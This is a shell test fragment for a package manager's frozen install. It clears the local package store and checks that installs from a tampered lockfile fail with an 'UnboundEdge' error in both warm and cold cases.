# Remove the suffixed slot from store so store matches the tampered lock.
rm -rf .quickpack/libs/x__qpk_*
: > "$tmp/si-ls.count"
if PATH="$tmp/si-bin:$PATH" "$qpk" install --frozen --no-build --endpoint metal --device apple-m5-max >m22_warm.log 2>&1; then
  echo "Group 6 M22: warm --frozen unexpectedly accepted unbound transitive range edge" >&2
  exit 1
fi
grep -q "UnboundEdge" m22_warm.log
test "$(wc -l < "$tmp/si-ls.count" | tr -d ' ')" -eq 0

rm -rf .quickpack
: > "$tmp/si-ls.count"
if PATH="$tmp/si-bin:$PATH" "$qpk" install --frozen --no-build --endpoint metal --device apple-m5-max >m22_cold.log 2>&1; then
  echo "Group 6 M22: cold --frozen unexpectedly accepted unbound transitive range edge" >&2
  exit 1
fi
grep -q "UnboundEdge" m22_cold.log
test "$(wc -l < "$tmp/si-ls.count" | tr -d ' ')" -eq 0
